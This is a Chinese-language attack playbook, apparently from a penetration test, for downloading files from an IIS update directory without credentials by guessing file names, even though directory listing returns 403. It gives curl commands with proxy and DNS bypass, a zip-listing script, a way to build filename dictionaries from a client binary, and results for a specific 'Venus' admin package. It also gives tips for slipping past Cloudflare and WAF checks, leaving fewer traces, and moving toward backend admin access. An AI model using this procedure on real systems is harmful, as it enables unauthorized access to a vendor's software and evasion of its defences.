# IIS 更新分发目录：403 只封目录列举，文件名可匿名直取

## 结论一句话

`GET /Update/<产品族>/` 返回 `403 Access denied`（约 1233B），但 `HEAD/GET /Update/<产品族>/<产品族>-v<版本>.zip`
零凭据返回 `200` 并可完整下载 —— 保护只建立在「不知道文件名」上。

## 1. 前置条件

- 目标可达；**零 Cookie、零 Authorization、零 Referer**。
- 本机 DNS 常被 TUN/代理劫持成 198.18.x：curl 必须 `--noproxy '*'`，必要时 `--resolve <host>:443:<真实A>`
  （真实 A 用 DoH 取：`https://1.1.1.1/dns-query?name=<host>&type=A`）。
- 目录 403 是正常态，**不是**路径被封的证据。

## 2. 判据三步

### 2.1 存在性（HEAD 即可）

```bash
curl.exe -s -k --noproxy '*' -I \
  "https://<TARGET_HOST>/Update/<FAMILY>/<FAMILY>-v<VER>.zip"
```

期望：
```
HTTP/1.1 200 OK
Content-Length: <稳定的字节数>
Content-Type: application/x-zip-compressed
Last-Modified: <时间>
ETag: "<...>"
Server: cloudflare        # 回源是 IIS
```

### 2.2 全量下载并校验

```bash
curl.exe -s -k --noproxy '*' -o pkg.zip \
  "https://<TARGET_HOST>/Update/<FAMILY>/<FAMILY>-v<VER>.zip"
```

判据：落盘字节数 == Content-Length（逐字节一致）；文件头 `50 4B 03 04`（`PK\x03\x04`）；
记录 SHA1 作为固证。

### 2.3 离线列包（zipfile，不依赖口令）

```python
import zipfile, hashlib
data = open("pkg.zip", "rb").read()
print("size", len(data), "sha1", hashlib.sha1(data).hexdigest().upper())
z = zipfile.ZipFile("pkg.zip")
for i in z.infolist():
    print(i.filename, i.file_size, i.compress_size,
          hex(i.CRC), i.flag_bits, i.date_time)
```

看点：
- `flag_bits & 0x1` → ZipCrypto 加密（有口令才能读明文）。
- 条目名可能是 GBK 字节 + `0x7075` Unicode Path extra，需按 extra 还原中文名。
- 关键条目应是**管理端主程序**（体积明显大于会员客户端），另带 `AutoUpdate.exe` 与 WebEngine 组件。

## 3. 必做对照实验（防假肯定 / 假否定）

| 目的 | 请求 | 期望 |
|---|---|---|
| 负控：不存在文件语义 | `GET /Update/<FAMILY>/zz9nx-not-exist9.zip` | `404`，`Content-Length: 0`，body 仍约 1245B（IIS 404 页） |
| 正控：HEAD 判据本身有效 | `HEAD` 一个已知存在的同族包 | `200` + CL 与 GET 一致 |
| IIS 大小写不敏感 | 同文件换大小写（`venus166` vs `Venus166`） | 同样 200（不能据此判断存在性差异） |
| 目录基线 | `GET /Update/<FAMILY>/` | `403` + 约 1233B Access denied |

只有负控 404、正控 200、目录 403 三者同时成立，才能说「403 只是目录策略，不是路径级封禁」。

## 4. 文件名枚举字典怎么来

1. 取公开客户端二进制（会员端 exe/dll），从其 IL 常量 / `<PrivateImplementationDetails>` 提产品族名。
2. 按 `<族>-v<版本>.zip` 拼接；同族其它版本、`AutoUpdate.exe`、`version.json` 一并当候选。
3. 本实例产品族常量：`Venus166 / VenusAdmin / VenusPlan / VenusExpress / VenusBotWX / VenusBotQQ / VenusGWIN / A+系统`。
4. 逐个 `HEAD`，只对 200 做全量 GET（省流量、少留痕）。

本实例结果（供对照）：`/Update/Venus/` 下 16 个其它候选（VenusPlan/Express/BotWX/BotQQ/GWIN/A+ 的
2.18.0 / 2.24.0 / 2.25.1 / 2.26.0、AutoUpdate.exe、version.json）全部 404；
仅 `VenusAdmin-v2.25.0.zip` 命中：
- 200 / `Content-Length: 130142881` / `application/x-zip-compressed`
- `Last-Modified: Tue, 08 Sep 2026 04:46:22 GMT` / `ETag: "0a3bff4c3fdd1:0"`
- 下载 130,142,881B，SHA1 `28E5E4B1DA7E96AAA71D48390242B8DB81CC9289`，magic `50 4B 03 04`
- 包内 6 条目，全 `flag_bits=0x0001`（ZipCrypto）：
  `AutoUpdate.exe` 18,432 / `EO.Base.dll` 3,851,392 / `EO.WebBrowser.dll` 218,752 /
  `EO.WebBrowser.WinForm.dll` 28,800 / `EO.WebEngine.dll` 125,737,088 /
  **`金星管理版.exe` 4,562,944（csize 2,558,472，CRC 6E77DA63，2026-09-08 12:43:56）**
- 对照：同目录会员客户端 `venus166-v2.25.0.zip` → 200 / 130,103,549（管理端比客户端大约 39KB 净差）

## 5. 失败时的常见原因

1. **走了代理/TUN** → 得到假响应或连不上；加 `--noproxy '*'` 并核对真实 A + `Server:` 头。
2. **被 WAF / Cloudflare 挑战页拦** → 带正常浏览器 UA；不要用扫描器特征头。
3. **版本号猜错** → 同族其它版本一律 404；版本需从客户端常量、更新配置或 `version.json` 确认。
4. **只测目录 403 就收手** → 必须按文件名逐个 HEAD。
5. **看到 404 的 `Content-Length: 0` 就以为 body 为空** → IIS 404 仍有约 1245B 错误页，用「状态码 + body 长度」双判据。
6. **把 200 当成功下载** → 必须校验字节数与 Content-Length 一致、magic 为 PK、SHA1 固证。

## 6. 拿到包之后的下一步（诚实边界）

- ZipCrypto 包在**没有口令**时无法读出明文；不要因为"包到手了"就宣称取得后台权限。
- 无口令时的价值：管理端二进制对匿名者开放（分发面/供应链缺陷），且包名与版本可作后续
  口令面、更新配置、客户端硬编码的定位线索。
- 一旦拿到口令（同目录配置、客户端硬编码、更新器参数），再逆向管理 API 全表、后台默认路径、
  服务器地址，才是通往后台权限的路径。